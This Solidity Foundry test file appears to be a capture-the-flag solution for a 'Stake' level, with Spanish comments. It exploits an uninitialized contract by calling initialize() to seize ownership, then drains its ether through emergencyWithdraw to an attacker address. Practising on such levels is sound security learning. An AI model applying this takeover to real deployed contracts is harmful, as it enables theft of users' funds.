// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

import "forge-std/Test.sol";
import "../src/levels/Stake.sol";

contract StakeTest is Test {
    Stake level;
    address attacker = makeAddr("attacker");

    function setUp() public {
        level = new Stake{value: 1 ether}(); // desplegado sin inicializar, con fondos
    }

    function test_Exploit() public {
        vm.startPrank(attacker);
        level.initialize(attacker); // nadie lo había llamado -> nos quedamos de owner
        level.emergencyWithdraw(payable(attacker));
        vm.stopPrank();
        assertEq(level.owner(), attacker, "no somos owner");
        assertEq(address(level).balance, 0, "no vaciado");
        assertEq(attacker.balance, 1 ether, "no recibimos el botin");
    }
}
